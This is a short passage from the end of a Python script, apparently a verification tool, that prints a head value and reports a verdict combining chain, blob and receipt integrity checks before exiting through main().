    print("Head:          %s" % head)
    print("")

    return report_verdict(chain_sound and blobs_sound and receipts_sound)


if __name__ == "__main__":
    sys.exit(main())
